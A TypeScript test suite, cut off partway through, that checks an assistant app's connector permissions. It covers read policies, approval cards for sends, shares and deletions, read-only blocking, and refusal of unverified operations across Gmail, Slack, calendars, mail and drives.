import { applyConnectionStates, clearConnections } from "../server/connectors/composio/status.ts";
import { syncDirectAccountsFromBroker, syncDirectConnections } from "../server/connectors/direct/store.ts";
import { confirmedBatch } from "./helpers/batch-receipt.ts";
import { hostedExamples, individuallyReviewedEdits } from "./helpers/hosted-operation-examples.ts";
import assert from "node:assert/strict";
import { mkdtempSync, realpathSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { it } from "node:test";
import { setImmediate } from "node:timers/promises";
import type { ActionKind, ActivityPart, AppId, ApprovalPart, Chat, DirectAppId } from "../shared/types.ts";
import { DIRECT_APP_IDS } from "../shared/types/connections.ts";
import { connectionRoutes } from "../server/routes/connections.ts";
import { sensitiveChanges, supportedChanges, type SensitiveChange } from "../shared/sensitive-changes.ts";
import { liveStandingGrants } from "../shared/standing-grants.ts";
import { TOOLKIT } from "../server/connectors/access.ts";
import { composioSpecs } from "../server/connectors/composio/index.ts";
import { actions, readTools, catalogEffect, unsupportedDelivery, unsupportedDeliveryDetail } from "../server/connectors/composio/operations.ts";
import { hostedParameterContracts, parameterCoverage } from "../server/connectors/composio/parameters.ts";
import { buildCalDavCalendarTools, buildICloudCalendarTools } from "../server/connectors/direct/caldav.ts";
import { buildMacCalendarTools } from "../server/connectors/direct/mac-calendar.ts";
import { buildDropboxTools } from "../server/connectors/direct/dropbox.ts";
import { buildICloudDriveTools } from "../server/connectors/direct/icloud-drive.ts";
import type { ImapFlow } from "imapflow";
import { mailPlacement } from "../server/connectors/direct/imap-operations.ts";
import { buildDirectMailTools, isDirectMailApp } from "../server/connectors/direct/mail.ts";
import { upsertDirectSecretAsync } from "../server/connectors/direct/store.ts";
import type { ToolSpec } from "../server/core/tools.ts";
import { RunSession } from "../server/engine/session.ts";
import { storeChatFile } from "../server/store/chat-files.ts";
import { LOCAL_USER, resetUser, user } from "../server/store/db.ts";
import { startTestBroker } from "./helpers/broker-harness.ts";
import { enrollDropbox } from "./helpers/dropbox.ts";
import { mockMacCalendarEnrollment } from "./helpers/mac-calendar.ts";

type Example = [read: string, args: Record<string, unknown>, change: string, kind: ActionKind];
const hosted = {
  "google-meet": ["GOOGLEMEET_LIST_CONFERENCE_RECORDS", { page_size: 20 }, "GOOGLEMEET_CREATE_MEET", "write"],
  "microsoft-teams": ["MICROSOFT_TEAMS_CHATS_GET_ALL_CHATS", { user_id: "me", top: 10 }, "MICROSOFT_TEAMS_TEAMS_POST_CHAT_MESSAGE", "send"],
  zoom: ["ZOOM_LIST_MEETINGS", { user_id: "me", type: "upcoming", page_size: 10 }, "ZOOM_CREATE_A_MEETING", "write"],
  gmail: ["GMAIL_FETCH_EMAILS", { query: "is:unread", verbose: true, include_payload: false, ids_only: false, user_id: "me", max_results: 100, label_ids: ["INBOX"] }, "GMAIL_SEND_EMAIL", "send"],
  outlook: ["OUTLOOK_SEARCH_EVENTS", { user_id: "me", start_datetime: "2026-11-01T08:00:00Z", end_datetime: "2026-11-30T17:00:00-08:00" }, "OUTLOOK_SEND_EMAIL", "send"],
  "google-calendar": ["GOOGLECALENDAR_EVENTS_LIST", { calendar_id: "primary", single_events: true, order_by: "startTime", time_min: "2026-11-26T00:00:00Z" }, "GOOGLECALENDAR_CREATE_EVENT", "write"],
  "google-drive": ["GOOGLEDRIVE_FIND_FILE", { q: "quarterly reports", spaces: "drive", page_size: 20 }, "GOOGLEDRIVE_CREATE_PERMISSION", "share"],
  "google-docs": ["GOOGLEDOCS_GET_DOCUMENT_BY_ID", { document_id: "fixture-doc", include_tabs_content: true }, "GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", "write"],
  "google-sheets": ["GOOGLESHEETS_GET_SHEET_NAMES", { spreadsheet_id: "fixture-sheet" }, "GOOGLESHEETS_VALUES_UPDATE", "write"],
  "google-slides": ["GOOGLESLIDES_PRESENTATIONS_GET", { presentation_id: "fixture-deck" }, "GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE", "write"],
  slack: ["SLACK_FETCH_CONVERSATION_HISTORY", { channel: "fixture-channel", inclusive: false, limit: 10 }, "SLACK_SEND_MESSAGE", "send"],
  notion: ["NOTION_QUERY_DATABASE", { database_id: "fixture-database", page_size: 50 }, "NOTION_UPDATE_PAGE", "write"],
  onedrive: ["ONE_DRIVE_ONEDRIVE_LIST_ITEMS", { folder_id: "root", top: 20 }, "ONE_DRIVE_UPDATE_DRIVE_ITEM_METADATA", "write"],
} satisfies Record<Exclude<AppId, DirectAppId>, Example>;
const mailArgs = { to: "recipient@example.test", subject: "Fixture", body: "Fixture" };
const outwardArgs: Partial<Record<AppId, Record<string, unknown>>> = {
  "google-meet": {},
  "microsoft-teams": { chat_id: "19:fixture@thread.v2", content: "Fixture", content_type: "text" },
  zoom: { topic: "Meeting", duration: 30, start_time: "2026-12-01T09:00:00Z" },
  "google-calendar": { calendar_id: "primary", summary: "Meeting", start_datetime: "2026-12-01T09:00:00Z", end_datetime: "2026-12-01T10:00:00Z" },
  gmail: { include_signature: false, recipient_email: "recipient@example.test", subject: "Fixture", body: "Fixture" },
  "google-slides": { presentationId: "fixture-deck", requests: [{ insertText: { objectId: "title", text: "Meeting", insertionIndex: 0 } }] },
  outlook: { to: "recipient@example.test", subject: "Fixture", body: "Fixture" },
  "google-drive": { file_id: "fixture-doc", type: "user", role: "reader", email_address: "recipient@example.test" },
  slack: { channel: "fixture-channel", markdown_text: "Fixture", unfurl_links: false, unfurl_media: false },
  "google-docs": { document_id: "fixture-doc", edit_docs: [{ insertText: { location: { index: 1 }, text: "Meeting" } }] },
  "google-sheets": { spreadsheet_id: "fixture-sheet", range: "Sheet1!A1", values: [["Meeting"]], value_input_option: "RAW" },
  notion: { page_id: "fixture-page", properties: { Name: { title: [{ text: { content: "Meeting" } }] } } },
  onedrive: { item_id: "item-1", name: "Minutes.docx" },
};
const direct = {
  "imap-mail": ["imap_mail_search", { unread_only: true }, "imap_mail_send", "send", mailArgs],
  "icloud-mail": ["icloud_mail_search", { unread_only: true }, "icloud_mail_send", "send", mailArgs],
  "proton-mail": ["proton_mail_search", { unread_only: true }, "proton_mail_send", "send", mailArgs],
  "yahoo-mail": ["yahoo_mail_search", { unread_only: true }, "yahoo_mail_send", "send", mailArgs],
  "icloud-calendar": ["icloud_calendar_list_events", { expand_recurring: true }, "icloud_calendar_create_event", "write",
    { title: "Fixture", start: "2026-11-26T09:00:00Z", end: "2026-11-26T10:00:00Z" }],
  "caldav-calendar": ["caldav_calendar_list_events", { expand_recurring: true }, "caldav_calendar_create_event", "write",
    { title: "Fixture", start: "2026-11-26T09:00:00Z", end: "2026-11-26T10:00:00Z" }],
  "mac-calendar": ["mac_calendar_list_events", {}, "mac_calendar_create_event", "write",
    { title: "Fixture", start: "2026-11-26T09:00:00Z", end: "2026-11-26T10:00:00Z" }],
  "icloud-drive": ["icloud_drive_list", {}, "icloud_drive_write", "write", { path: "fixture.txt", content: "fixture" }],
  dropbox: ["dropbox_list", {}, "dropbox_create_folder", "write", { path: "/Fixture" }],
} satisfies Record<DirectAppId, [...Example, Record<string, unknown>]>;

const directMailApps = DIRECT_APP_IDS.filter(isDirectMailApp);
function serverFixture(app: DirectAppId) {
  if (app === "imap-mail") return { imapHost: "imap.example.test", smtpHost: "smtp.example.test" };
  if (app === "caldav-calendar") return { caldavUrl: "https://calendar.example.test/" };
  return {};
}

const batch = "COMPOSIO_MULTI_EXECUTE_TOOL";
const routedBatch = (selector: string | null = "account") => ({ name: batch, inputSchema: { type: "object" as const,
  properties: { tools: { items: { properties: selector ? { [selector]: { type: "string" } } : {} } } } } });
const model = { provider: "test", id: "test", name: "Test" };
function chat(): Chat {
  return { id: "permissions", title: "Fixture", projectId: null, createdAt: 1, updatedAt: 1, model: null, pinned: false,
    memoryPaused: false, privateSources: ["notes", "memory"], running: false, waiting: null, preview: "" };
}
function cards(session: RunSession) {
  return session.current.parts?.filter((p): p is ApprovalPart => p.type === "approval") ?? [];
}
async function decide(session: RunSession, kind: ApprovalPart["kind"], approve: boolean) {
  await setImmediate();
  const card = cards(session).find(p => p.status === "pending");
  assert.ok(card);
  assert.equal(card.kind, kind);
  assert.ok(session.decide({ partId: card.id, decision: approve ? "approve" : "deny" }));
  return card;
}

it("requires a policy example for every shipped connection and a declared effect for every advertised operation", () => {
  assert.deepEqual(Object.keys(hosted).sort(), Object.keys(TOOLKIT).sort());
  assert.deepEqual([...Object.keys(hosted), ...Object.keys(direct)].sort(), user(LOCAL_USER).connections.map(c => c.app).sort());
  for (const [id, examples] of Object.entries(hostedExamples)) {
    const app = id as keyof typeof hostedExamples;
    const advertised = [...readTools[app]!, ...Object.values(actions[app]!).flat()];
    assert.deepEqual(advertised.sort(), examples.map(([slug]) => slug).sort(), app);
  }
});

for (const app of [...Object.keys(hosted), ...Object.keys(direct)] as AppId[]) {
  it(`${app} dispatches repeated reads under Allow, applies both ask policies and blocks changes in read-only mode`, { timeout: 5000 }, async t => {
    resetUser(LOCAL_USER);
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    const dispatched: string[] = [];
    const outgoingChanges: Record<string, unknown>[] = [];
    let refresh: () => Promise<void>;
    let tools: ToolSpec[], readTool: string, changeTool: string, kind: ActionKind;
    let readArgs: Record<string, unknown>, changeArgs: Record<string, unknown>;
    if (Object.hasOwn(hosted, app)) {
      refresh = async () => {
        clearConnections(LOCAL_USER);
        applyConnectionStates(LOCAL_USER, { results: { [TOOLKIT[app]!]: { has_active_connection: true, status: "ACTIVE",
          connected_accounts: [{ id: "ca_fixture", status: "ACTIVE" }] } } });
      };
      const [read, args, change, effect] = hosted[app as keyof typeof hosted];
      Object.assign(conn, { state: "ready", accounts: [{ id: "fixture", composioId: "ca_fixture", status: "active", connectedAt: 1, label: "Fixture" }] });
      tools = composioSpecs(LOCAL_USER, [routedBatch()], async (_name, payload) => {
        const calls = payload.tools as { tool_slug: string; arguments: Record<string, unknown> }[];
        dispatched.push(...calls.map(c => c.tool_slug));
        outgoingChanges.push(...calls.filter(c => c.tool_slug === change).map(c => c.arguments));
        return { text: "Fixture read", structured: { successful: true, data: { results: calls.map((c, index) => ({
          index, tool_slug: c.tool_slug, response: { successful: true, data: {} },
        })) } } };
      });
      readTool = changeTool = batch;
      readArgs = { tools: [{ tool_slug: read, arguments: args }] };
      changeArgs = { tools: [{ tool_slug: change, arguments: outwardArgs[app] ?? { title: "Meeting about attendees" } }] };
      kind = effect;
    } else {
      const id = app as DirectAppId;
      const [read, args, change, effect, changeParams] = direct[id];
      // Exercise production account resolution and review. Only provider I/O is replaced.
      const broker = startTestBroker();
      t.after(() => broker.close());
      refresh = async () => {
        const call = broker.client.call.bind(broker.client);
        try {
          broker.client.call = async () => { throw new Error("Account list unavailable"); };
          await assert.rejects(syncDirectAccountsFromBroker, /unavailable/);
          assert.equal(conn.state, "disabled");
          broker.client.call = async <T>() => [] as T;
          await syncDirectAccountsFromBroker();
          syncDirectConnections(LOCAL_USER, id);
        } finally { broker.client.call = call; }
        await syncDirectAccountsFromBroker();
        syncDirectConnections(LOCAL_USER, id);
      };
      let fixtureTarget = "fixture.txt";
      if (id === "icloud-drive") {
        const folderPath = mkdtempSync(join(tmpdir(), "unswitch-policy-drive-"));
        t.after(() => rmSync(folderPath, { recursive: true, force: true }));
        fixtureTarget = join(realpathSync(folderPath), "fixture.txt");
        await upsertDirectSecretAsync(LOCAL_USER, { app: id, folderPath });
        tools = buildICloudDriveTools();
      } else if (id === "dropbox") {
        await enrollDropbox(t, broker.client);
        tools = buildDropboxTools();
      } else if (id === "mac-calendar") {
        const enroll = mockMacCalendarEnrollment(t, broker.client);
        await enroll("Work");
        tools = buildMacCalendarTools();
      } else {
        await upsertDirectSecretAsync(LOCAL_USER, { app: id, email: "fixture@example.test", password: "fixture", ...serverFixture(id) });
        tools = id === "icloud-calendar" ? buildICloudCalendarTools() : id === "caldav-calendar" ? buildCalDavCalendarTools() : buildDirectMailTools(id);
      }
      tools = tools.map(tool => ({ ...tool,
        // The file helper normally supplies this stat before the permission decision.
        targetIdentity: id === "mac-calendar" ? tool.targetIdentity : tool.name.endsWith("_calendar_create_event") ? () => JSON.stringify({ accountId: conn.accounts![0].id,
          connectedAt: conn.accounts![0].connectedAt, name: "Home",
          url: id === "caldav-calendar" ? "https://calendar.example.test/home/" : "https://caldav.icloud.com/home/" })
          : id === "dropbox" && tool.targetIdentity ? () => JSON.stringify({ change: "", places: [{ path: "/Fixture", kind: "none" }] })
          : tool.targetIdentity ? () => JSON.stringify({ exists: false, path: fixtureTarget, mode: 0, size: 0, identity: "" }) : undefined,
        run: args => {
          dispatched.push(tool.name);
          if (tool.name === change) outgoingChanges.push(args);
          return { text: "Fixture read", summary: "Done" };
        },
      }));
      [readTool, readArgs, changeTool, changeArgs, kind] = [read, args, change, changeParams, effect];
    }
    Object.assign(conn, { access: "read", readPolicy: "allow" });
    const requestText = "Look for quarterly reports in fixture-doc, fixture-sheet, fixture-deck, fixture-channel and fixture-database.";
    const session = new RunSession(LOCAL_USER, chat(), model, tools, { requestText });
    t.after(() => session.stop());
    const call = (id: string, name: string, args: Record<string, unknown>) => session.callTool(id, name, args, AbortSignal.timeout(1200));
    for (let i = 0; i < 2; i++) {
      const result = await call("auto" + i, readTool, readArgs);
      assert.equal(result.isError, false, result.text);
    }
    const denied = await call("blocked", changeTool, changeArgs);
    assert.equal(denied.isError, true);
    assert.match(denied.text, /read.only|writ(e|able)/i);
    assert.deepEqual(cards(session), []);
    assert.equal(dispatched.length, 2);
    conn.readPolicy = "chat";
    const first = call("once", readTool, readArgs);
    assert.equal((await decide(session, "read", true)).readDuration, "chat");
    assert.equal((await first).isError, false);
    assert.equal((await call("remembered", readTool, readArgs)).isError, false);
    assert.equal(cards(session).length, 1);
    conn.readPolicy = "each";
    for (let i = 0; i < 2; i++) {
      const pending = call("each" + i, readTool, readArgs);
      assert.equal((await decide(session, "read", true)).readDuration, "once");
      assert.equal((await pending).isError, false);
    }
    conn.readPolicy = "allow";
    conn.access = "ask";
    const change = call("review-change", changeTool, changeArgs);
    await decide(session, kind, false);
    assert.equal((await change).isError, true);
    assert.equal(dispatched.length, 6);
    conn.access = "write";
    conn.disclosurePolicy = "trust";
    if (app === "google-calendar" || app === "icloud-calendar" || app === "caldav-calendar" || app === "mac-calendar") {
      const publication = call("publish", changeTool, changeArgs);
      const card = await decide(session, "write", true);
      assert.equal(card.sensitiveScopes?.[0].effect, "calendarPublish");
      assert.equal((await publication).isError, false);
    } else if (app === "google-meet" || app === "zoom") {
      const create = call("new-meeting", changeTool, changeArgs);
      const card = await decide(session, "write", true);
      assert.deepEqual(card.sensitiveScopes, [{ effect: "createMeeting", target: null }]);
      assert.equal((await create).isError, false);
      const expected = app === "google-meet" ? { config: { accessType: "RESTRICTED", entryPointAccess: "ALL" } }
        : { ...outwardArgs.zoom, type: 2, user_id: "me", settings__waiting__room: true, settings__use__pmi: false,
          settings__join__before__host: false, settings__auto__recording: "none" };
      assert.deepEqual(outgoingChanges, [expected]);
      assert.deepEqual(JSON.parse(card.details!)[0].with, expected);
    } else if (kind === "write") {
      const previousCards = cards(session).length;
      const ordinaryEdit = await call("ordinary-write", changeTool, changeArgs);
      assert.equal(ordinaryEdit.isError, false, ordinaryEdit.text);
      assert.equal(cards(session).length, previousCards, "broad write permits the ordinary edit in this fixture");
      assert.equal(outgoingChanges.length, 1);
    } else {
      const expected = Object.hasOwn(hosted, app) ? outwardArgs[app] : mailArgs;
      const destination = app === "slack" ? "fixture-channel" : app === "microsoft-teams" ? "19:fixture@thread.v2" : "recipient@example.test";
      for (const allow of [false, true]) {
        const count: number = dispatched.length;
        const outward = call("write-" + allow, changeTool, changeArgs);
        const card = await decide(session, kind, allow);
        assert.ok(card.details?.includes(destination), "the card identifies the destination");
        assert.equal(card.canAlways, true);
        if (app !== "google-drive") {
          const effect: SensitiveChange = app === "slack" || app === "microsoft-teams" ? "postMessage" : "sendMail";
          assert.deepEqual(card.sensitiveScopes, [{ effect, target: destination }]);
        }
        assert.equal((await outward).isError, !allow);
        assert.equal(dispatched.length, count + Number(allow));
        assert.equal(outgoingChanges.length, Number(allow));
        if (allow) assert.deepEqual(outgoingChanges[0], expected);
      }
    }

    const toggle = (enabled: boolean) => connectionRoutes.request("/connections/" + app + "/enabled", {
      method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ enabled }),
    });
    assert.equal((await toggle(false)).status, 200);
    await refresh();
    assert.equal(conn.state, "disabled");
    const before = dispatched.length;
    assert.equal((await call("disabled-after-refresh", readTool, readArgs)).isError, true);
    assert.equal(dispatched.length, before);
    assert.equal((await toggle(true)).status, 200);
    assert.equal((await call("fresh-after-enable", readTool, readArgs)).isError, false);
    assert.equal(dispatched.length, before + 1);
  });
}

it("requires a verified operation before any hosted connector can use read-only access or a standing grant", async () => {
  resetUser(LOCAL_USER);
  const { reviewFor } = await import("../server/connectors/composio/index.ts");
  for (const app of Object.keys(hosted) as (keyof typeof hosted)[]) {
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { state: "ready", access: "read", readPolicy: "allow" });
    const read = (tool_slug: string) => ({ tool_slug, arguments: {} });
    for (const slug of readTools[app]!) {
      // Hosted download tools are reserved for the broker's verified file reader.
      const reserved = slug === "GMAIL_GET_ATTACHMENT" || slug === "GOOGLEDRIVE_DOWNLOAD_FILE";
      assert.equal(reviewFor(LOCAL_USER, { tools: [read(slug)] }, { privateSources: ["notes"] }).outcome, reserved ? "refuse" : "allow", slug);
    }
    for (const names of Object.values(actions[app]!)) {
      for (const slug of names) assert.equal(reviewFor(LOCAL_USER, { tools: [read(slug)] }).outcome, "refuse", slug);
    }
    const unknown = { tools: [read(TOOLKIT[app]!.toUpperCase() + "_GET_NEW_PROVIDER_OPERATION")] };
    assert.equal(reviewFor(LOCAL_USER, unknown).outcome, "refuse", app);
    conn.access = "write";
    conn.accounts = [{ id: "local-account", label: "Test", status: "active", connectedAt: 1 }];
    conn.standing = [{ kind: "write", accountId: "local-account", connectedAt: 1 }, { kind: "send", accountId: "local-account", connectedAt: 1 }];
    const review = reviewFor(LOCAL_USER, unknown);
    assert.ok(review.outcome === "ask" && review.request.reason === "unverified-tool" && review.request.noAlways, app);
    assert.equal(review.grant, undefined);
  }
});

it("distinguishes calendar invites from private event edits and reads of objects named for changes", async () => {
  const { classifyAction, trustForSlug } = await import("../server/connectors/access.ts");
  for (const slug of ["GOOGLECALENDAR_CREATE_EVENT", "GOOGLECALENDAR_PATCH_EVENT"]) {
    assert.equal(classifyAction(slug, { summary: "Discuss invitees and guests" }, trustForSlug(slug)).kind, slug.endsWith("PATCH_EVENT") ? "invite" : "write");
    for (const args of [{ attendees: [{ email: "guest@example.test" }] }, { body: { sendUpdates: "all" } }]) {
      assert.equal(classifyAction(slug, args, trustForSlug(slug)).kind, "invite");
    }
  }
  for (const slug of ["GMAIL_GET_DRAFT", "GMAIL_LIST_DRAFTS", "GMAIL_LIST_SEND_AS", "GMAIL_LIST_FILTERS"]) {
    assert.equal(classifyAction(slug, {}, trustForSlug(slug)).kind, null);
  }
});

it("keeps every advertised outward action and deletion under individual review across access levels, trust and old grants", async () => {
  resetUser(LOCAL_USER);
  const { reviewFor } = await import("../server/connectors/composio/index.ts");
  for (const [app, group] of Object.entries(actions)) {
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { state: "ready", accounts: [{ id: "fixture", composioId: "ca_test", label: "Fixture", status: "active", connectedAt: 1 }] });
    for (const [effect, operations] of Object.entries(group)) {
      if (effect === "change") continue;
      for (const slug of operations) for (const access of ["read", "ask", "write"] as const) {
        conn.access = access;
        conn.standing = [{ kind: "share", accountId: "ca_test", connectedAt: 1 }, { kind: "send", accountId: "ca_test", connectedAt: 1 }];
        for (const trust of ["ask", "trust"] as const) for (const sources of [[], ["notes"]]) {
          conn.disclosurePolicy = trust;
          const payload = { tools: [{ tool_slug: slug, account: "Fixture", arguments: { attendees: ["recipient@example.test"] } }] };
          const result = reviewFor(LOCAL_USER, payload, { privateSources: sources });
          assert.equal(result.outcome, access === "read" ? "refuse" : "ask", slug);
          if (result.outcome === "ask") {
            assert.match(result.request.details!, /recipient@example.test/, slug);
            const verifiedCalOutbound = slug === "GOOGLECALENDAR_CREATE_EVENT" && sources.length > 0 && trust === "ask";
            assert.deepEqual(
              result.request.disclosureTrustTarget,
              verifiedCalOutbound ? { kind: "connection", app: "google-calendar", label: "Google Calendar" } : undefined,
              slug,
            );
            if (effect !== "invite" || access !== "ask" || sources.length && trust === "ask") {
              assert.equal(result.grant, undefined, slug);
              const knownCalendar = slug === "GOOGLECALENDAR_CREATE_EVENT";
              assert.equal(result.request.noAlways, !knownCalendar, slug);
              if (verifiedCalOutbound) assert.deepEqual(result.sensitiveGrants?.map(g => g.sensitive.effect), ["calendarPublish", "calendarInvite"], slug);
            }
          }
        }
      }
    }
  }
});

it("binds iCloud event writes to the reviewed collection and checks read permission before discovery and dispatch", { timeout: 10000 }, async t => {
  resetUser(LOCAL_USER);
  let collection = "personal", listCount = 0, fail = false, redirect = false;
  let duringList: (() => void) | undefined;
  let duringPrincipal: (() => void) | undefined;
  const transport: { method: string; url: string; body: string }[] = [];
  const broker = startTestBroker({ providerFetch: async (input, init) => {
    const url = String(input), method = init?.method ?? "";
    transport.push({ method, url, body: String(init?.body ?? "") });
    if (method === "PUT") return redirect ? new Response(null, { status: 307, headers: { location: "/shared/event.ics" } }) : new Response(null, { status: 201 });
    assert.equal(method, "PROPFIND");
    if (fail) return new Response(null, { status: 503 });
    const parsedUrl = new URL(url);
    if (parsedUrl.hostname === "caldav.icloud.com" && parsedUrl.pathname === "/") { duringPrincipal?.(); return new Response("<current-user-principal><href>/user/</href></current-user-principal>"); }
    if (parsedUrl.pathname === "/user/") return new Response("<calendar-home-set><href>/cal/</href></calendar-home-set>");
    assert.equal(parsedUrl.pathname, "/cal/");
    listCount++;
    duringList?.();
    // A new default on a third discovery must never receive the reviewed write.
    const target = listCount > 2 ? "shared" : collection;
    return new Response(`<response><href>/cal/${target}/</href><resourcetype><calendar/></resourcetype><displayname>${target}</displayname></response>`);
  } });
  t.after(() => broker.close());
  await upsertDirectSecretAsync(LOCAL_USER, { app: "icloud-calendar", email: "me@example.test", password: "test" });
  const conn = user(LOCAL_USER).connections.find(c => c.app === "icloud-calendar")!;
  Object.assign(conn, { access: "ask", readPolicy: "chat", disclosurePolicy: "trust" });
  const record = chat();
  user(LOCAL_USER).chats.push(record);
  const session = new RunSession(LOCAL_USER, record, model, buildICloudCalendarTools());
  session.begin();
  t.after(() => session.stop());
  const create = (id: string, account = "me@example.test") => session.callTool(id, "icloud_calendar_create_event", { account, title: "Lunch", start: "2026-11-30", end: "2026-12-01", all_day: true });
  async function pending(kind: string) {
    for (let i = 0; i < 100; i++) {
      await setImmediate();
      const card = cards(session).find(p => p.status === "pending");
      if (card) { assert.equal(card.kind, kind); return card; }
    }
    assert.fail("Missing " + kind + " card");
  }
  const answer = (card: ApprovalPart, yes: boolean) => assert.ok(session.decide({ partId: card.id, decision: yes ? "approve" : "deny", via: "click" }));
  const denied = create("decline-read");
  answer(await pending("read"), false);
  assert.ok((await denied).isError);
  assert.equal(transport.length, 0);
  const first = create("event");
  const read = await pending("read");
  assert.equal(read.readDuration, "chat");
  assert.equal(transport.length, 0);
  answer(read, true);
  const card = await pending("write");
  assert.match(card.details!, /https:\/\/caldav\.icloud\.com\/cal\/personal\//);
  assert.match(card.account!, /me@example.test/);
  assert.ok(card.fields.some(f => f.label === "When" && f.value.endsWith(", all day")));
  answer(card, true);
  assert.equal((await first).isError, false);
  assert.equal(listCount, 2);
  const writes = () => transport.filter(r => r.method === "PUT");
  assert.match(writes()[0].url, /^https:\/\/caldav\.icloud\.com\/cal\/personal\/[^/]+\.ics$/);
  assert.match(writes()[0].body, /SUMMARY:Lunch/);

  await upsertDirectSecretAsync(LOCAL_USER, { app: "icloud-calendar", email: "other@example.test", password: "test" });
  const beforeOther = transport.length;
  const other = create("other-account", "other@example.test");
  const otherRead = await pending("read");
  assert.match(otherRead.account!, /other@example.test/);
  answer(otherRead, false);
  assert.ok((await other).isError);
  assert.equal(transport.length, beforeOther);

  listCount = 0;
  const changed = create("change-default");
  const prior = await pending("write");
  collection = "shared";
  answer(prior, true);
  assert.match((await changed).text, /target changed/i);
  assert.equal(writes().length, 1);
  fail = true;
  assert.ok((await create("discovery-failed")).isError);
  assert.equal(writes().length, 1);
  fail = false;
  redirect = true;
  const redirected = create("redirect");
  answer(await pending("write"), true);
  assert.ok((await redirected).isError);
  assert.equal(writes().length, 2);
  assert.ok(writes().every(w => !w.url.endsWith("/shared/event.ics")));

  const { revokeChatReadGrant } = await import("../server/connectors/read-policy.ts");
  const revoked = create("revoked-during-discovery");
  const waiting = await pending("write");
  duringList = () => { assert.ok(revokeChatReadGrant(LOCAL_USER, record.id, record.readGrants![0])); };
  answer(waiting, true);
  assert.ok((await revoked).isError);
  assert.equal(writes().length, 2);
  const readsBefore = transport.length;
  const fresh = create("after-revoke");
  answer(await pending("read"), false);
  assert.ok((await fresh).isError);
  assert.equal(transport.length, readsBefore);

  duringList = undefined;
  for (const phase of ["gate", "execute"]) for (const change of ["disable", "revoke", "stop"]) {
    conn.state = "ready";
    conn.access = "write";
    const account = conn.accounts!.find(a => a.label === "me@example.test")!;
    conn.standing = [{ kind: "share", accountId: account.id, connectedAt: account.connectedAt!, sensitive: { effect: "calendarPublish", target: null } }];
    listCount = 0;
    const record = { ...chat(), id: phase + change };
    user(LOCAL_USER).chats.push(record);
    const run = new RunSession(LOCAL_USER, record, model, buildICloudCalendarTools());
    const request = { title: "Lunch", account: "me@example.test", start: "2026-12-02", end: "2026-12-03", all_day: true };
    const changePermission = () => {
      if (change === "stop") run.stop();
      else if (change === "disable") conn.state = "disabled";
      else assert.ok(revokeChatReadGrant(LOCAL_USER, record.id, record.readGrants![0]));
    };
    duringPrincipal = phase === "gate" ? changePermission : undefined;
    let before: number = transport.length;
    const gate = run.gate("event", "icloud_calendar_create_event", request);
    await decide(run, "read", true);
    if (phase === "gate") assert.ok(await gate);
    else {
      assert.equal(await gate, null);
      before = transport.length;
      duringPrincipal = changePermission;
      assert.ok((await run.execute("event", "icloud_calendar_create_event", request)).isError);
    }
    assert.deepEqual(transport.slice(before).map(r => r.method), ["PROPFIND"], phase + " " + change);
    run.stop();
  }
});

for (const app of directMailApps) {
  it(`${app} reviews the mailbox lookup before a move and keeps sending separate from account-read consent`, async t => {
    resetUser(LOCAL_USER);
    const broker = startTestBroker();
    t.after(() => broker.close());
    const acct = await upsertDirectSecretAsync(LOCAL_USER, { app, email: "qa@example.test", password: "test", ...serverFixture(app) });
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { access: "write", readPolicy: "chat", disclosurePolicy: "trust" });
    const calls: string[] = [];
    t.mock.method(broker.client, "call", async (method: string, params: { op: string; accountId: string }) => {
      assert.equal(method, "direct.mailOp");
      assert.equal(params.accountId, acct.id);
      calls.push(params.op);
      if (params.op === "placement") return { kind: "delete", folder: "Trash" };
      throw new Error("Unexpected provider operation: " + params.op);
    });
    const session = new RunSession(LOCAL_USER, chat(), model, buildDirectMailTools(app));
    t.after(() => session.stop());
    const prefix = app.replace("-", "_");
    for (const policy of ["chat", "each"] as const) {
      conn.readPolicy = policy;
      const send = session.callTool("send-" + policy, prefix + "_send", { ...mailArgs, account: acct.id });
      await decide(session, "send", false);
      assert.ok((await send).isError);
      assert.deepEqual(calls, []);
      assert.deepEqual(session.chat.readGrants ?? [], []);
    }
    conn.readPolicy = "chat";
    const move = (id: string) => session.callTool(id, prefix + "_update_message", {
      account: acct.id, folder: "INBOX", uid: 3, uid_validity: "1", action: "move", destination_folder: "Trash",
    });
    const first = move("blocked-move");
    await decide(session, "read", false);
    assert.ok((await first).isError);
    assert.deepEqual(calls, []);
    const next = move("review-move");
    assert.equal((await decide(session, "read", true)).readDuration, "chat");
    await decide(session, "delete", false);
    assert.ok((await next).isError);
    const again = move("repeat-move");
    await decide(session, "delete", false);
    assert.ok((await again).isError);
    assert.deepEqual(calls, ["placement", "placement"]);
  });
}

function hostedFixture(app: AppId, respond: (slug: string, args: Record<string, unknown>) => Record<string, unknown> = () => ({})) {
  resetUser(LOCAL_USER);
  const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
  Object.assign(conn, { state: "ready", access: "write", disclosurePolicy: "trust", accounts: [
    { id: "fixture", composioId: "ca_fixture", status: "active", connectedAt: 1, label: "Fixture" },
  ] });
  const delivered: Record<string, unknown>[] = [];
  const tools = composioSpecs(LOCAL_USER, [routedBatch()], async (_name, payload) => {
    delivered.push(structuredClone(payload));
    const calls = payload.tools as { tool_slug: string; arguments: Record<string, unknown> }[];
    const results = calls.map((call, index) => ({ index, tool_slug: call.tool_slug,
      response: { successful: true, data: respond(call.tool_slug, call.arguments) } }));
    const structured = { successful: true, data: { results } };
    return { text: JSON.stringify(structured), structured };
  });
  const session = (unattended = false, privateSources: string[] = []) => new RunSession(LOCAL_USER, { ...chat(), privateSources }, model, tools, { unattended });
  const step = (tool_slug: string, args: Record<string, unknown>) => ({ tool_slug, arguments: args });
  return { conn, delivered, session, step };
}

it("checks every Slides operation before dispatch, including mixed and unattended batches", async () => {
  const { conn, delivered, session, step } = hostedFixture("google-slides");
  const edit = { insertText: { objectId: "title", text: "Reviewed", insertionIndex: 0 } };
  const remove = { deleteObject: { objectId: "slide-2" } };
  const unknown = { futureProviderAction: { objectId: "slide-3" } };
  for (const access of ["read", "ask", "write"] as const) for (const unattended of [false, true]) {
    conn.access = access;
    for (const requests of [[edit], [remove], [edit, remove], [unknown], [unknown, remove]]) {
